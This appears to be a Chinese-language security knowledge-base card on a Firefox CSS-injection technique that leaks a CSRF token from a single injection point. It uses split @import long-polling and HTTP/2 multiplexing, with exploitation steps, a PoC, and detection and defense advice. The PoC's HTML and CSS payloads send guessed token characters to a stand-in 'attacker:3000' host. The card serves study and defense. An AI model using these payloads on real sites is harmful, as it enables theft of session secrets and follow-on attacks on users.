---
id: web-generic-xs-leaks-firefox-css-import-http2-single-injection
title: Firefox 单注入点 CSS 外带：多 <style> 拆分 @import 长轮询 + HTTP/2 多路复用绕过 6 连接死锁
type: scenario
domain: web
path: web/generic/xs-leaks
technique: firefox-css-import-http2-single-injection-exfil
tags:
- web
- css-injection
- xs-leaks
- exfiltration
- firefox
- http2
- css-import
- long-polling
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1207
  verified_at: '2026-12-14T02:41:35+08:00'
  notes: 已对照原文全文与1张靶场截图核对：多style拆分@import、HTTP/2多路复用绕过6连接死锁、单次加载内3秒泄露的时序与原文一致；CVE-2019-17016仅为作者发现背景，未作为本卡CVE属正确；与通用SIC递归卡为Firefox专项变体，非重复
url: /docs/web/generic/xs-leaks/web-generic-xs-leaks-firefox-css-import-http2-single-injection/
draft: false
kb_aliases:
- Firefox CSS 数据泄露
- 单一注入点 CSS 外带
- HTTP/2 CSS 外带
- '@import 长轮询 Firefox'
- 6 连接死锁绕过
---

## 一句话结论

在 CSP 禁止脚本、只有样式注入点的场景下，Firefox 可以单次注入、免刷新逐字符外带秘密：把多个 `@import` 拆进独立的 `<style>` 元素（Firefox 才会分别评估），每个导入由攻击者服务器挂起直到上一字符泄露，再用 HTTP/2 多路复用（Firefox 单连接默认约 100 个并发流）避免 6 个 TCP 连接被挂起导入占满造成的死锁。

## 原理

- **基础外带原语**：属性选择器命中即发请求——`input[name='csrftoken'][value^='a'] { background: url(//attacker/leak/a) }`，逐候选字符生成规则，服务器收到回连即得知当前位。
- **单注入点轮询**：一次注入多个 `@import url(//attacker/polling?index=N)`；服务器对第 i 个请求先挂起不响应，等第 i-1 个字符泄露后再返回第 i 轮样式表（包含已知前缀 + 下一字符的全部候选）。这样无需重新加载页面/iframe 就能连续评估多轮。
- **Firefox 的同步样式表处理**：同一 `<style>` 中的多个 `@import` 必须全部处理完 Firefox 才会应用任何规则，挂起的导入会阻塞整张表；把每个导入放进独立的 `<style>` 元素后，Firefox 分别处理，已返回的样式立即生效。
- **6 连接死锁**：Firefox 对单个服务器默认最多 6 个并发 TCP 连接。若按字符数排入 10 个挂起导入，前 6 个占满连接，后续泄露请求排在队尾，永远无法到达服务器。
- **HTTP/2 多路复用**：HTTP/2 允许单条 TCP 连接承载多个并发请求（流）；Firefox 默认 `network.http.spdy.default-concurrent` 约 100，足以覆盖逐字符轮询的挂起请求。需要更多并发时，用不同主机名（如 `localhost` 与 `127.0.0.1`）建立第二条 TCP 连接继续扩展。
- 原文利用在 HTTP/2 上实现，泄露完整 CSRF 令牌不超过 3 秒；场景前提是令牌在页面重载后会变化，因此必须在一次加载内完成全部字符泄露。

## 触发条件

- 存在 HTML/CSS 注入点，能插入多个 `<style>`/`@import`。
- CSP 禁止脚本（如 `script-src 'none'`）但允许外部样式表（`style-src` 含攻击者域名），且 `img-src`/`default-src` 允许回连图片。
- 秘密位于可被属性选择器匹配的 DOM 属性（如 `<input value>`），且页面重载后秘密会变化（必须单次加载内泄露）。
- 攻击者服务器支持 HTTP/2；目标浏览器为 Firefox（其同步样式表处理与并发流上限是手法成立的关键）。

## 利用步骤

1. 注入 N 个独立样式标签，每个导入一个轮询端点（`index` 对应字符位置）：
   `<style>@import url(https://attacker:3000/polling/sess/0);</style>` … `index=N`。
2. 服务器对 `index=0` 立即返回第 0 位候选规则集（每个候选一条属性选择器 + `background:url(.../leak/sess/<候选>)`），对其余请求挂起。
3. 浏览器命中真实字符后回连 `/leak/sess/<候选>`；服务器记录该字符并释放 `index=1` 的挂起请求，返回“已知前缀 + 第 1 位候选”的规则集。
4. 重复上述过程直至拼出完整秘密；所有请求经 HTTP/2 承载以避免 6 连接死锁。
5. 并发仍不足时，把部分端点换成第二个主机名（`localhost` 与 `127.0.0.1`）建立额外 TCP 连接。

## PoC

```html
<!-- 一次注入，按字符位置拆分多个独立 style -->
<style>@import url(https://attacker:3000/polling/sess/0);</style>
<style>@import url(https://attacker:3000/polling/sess/1);</style>
<style>@import url(https://attacker:3000/polling/sess/2);</style>
<!-- ... index 到秘密长度-1 ... -->
```

```css
/* /polling/sess/0 返回：第 0 位候选（命中即回连） */
input[name='csrftoken'][value^='a'] { background: url(https://attacker:3000/leak/sess/a); }
input[name='csrftoken'][value^='b'] { background: url(https://attacker:3000/leak/sess/b); }
/* ... 其余候选 ... */

/* 收到首位 s 后，/polling/sess/1 返回：前缀 + 第 1 位候选 */
input[name='csrftoken'][value^='sa'] { background: url(https://attacker:3000/leak/sess/sa); }
input[name='csrftoken'][value^='sb'] { background: url(https://attacker:3000/leak/sess/sb); }
/* ... */
```

## 变体与关联

- 关联：[[web-generic-xs-leaks-css-import-recursion-sequential-exfil]] 是通用的 `@import` 递归长轮询链（SIC），已提到 Firefox 多 `<style>` 拆分与并发连接限制；本卡是其 Firefox 专项变体，增量在于用 HTTP/2 多路复用（默认约 100 并发流）替代“多子域分散连接”来解决 6 连接死锁，并给出单注入点逐字符的完整服务端时序。
- 关联：[[web-generic-xs-leaks-css-attribute-selector-exfil]]（基础属性选择器外带原语）、[[web-generic-xs-leaks-css-custom-property-var-fallback-exfil]]（单轮多候选汇聚）。
- 边界：CSP `style-src` 禁止攻击者域、秘密不落在可匹配属性、页面重载后秘密不变（可改用多轮重载方案）、浏览器非 Firefox 或服务器不支持 HTTP/2 时，该专项时序不成立。

## 检测与防御

- 防御：`style-src` 严格白名单（不允许任意外部样式表）；`img-src`/`connect-src` 限制外域回连；不要把 CSRF 令牌等秘密放进可被属性选择器匹配的 DOM 属性，必要时改为脚本运行时读取/一次性值。
- 检测：同一页面注入大量指向陌生域名的 `<style>@import`；单个客户端对同一域名维持多个挂起请求/大量 HTTP/2 流并伴随规律性的图片回连；短时间内同一会话的多轮 `@import` 请求。
- 加固：对 HTML 注入点做输出编码（HTML/CSS 上下文分别转义）；敏感令牌在页面重载后轮换（提高单次泄露难度，但不能替代 CSP）。
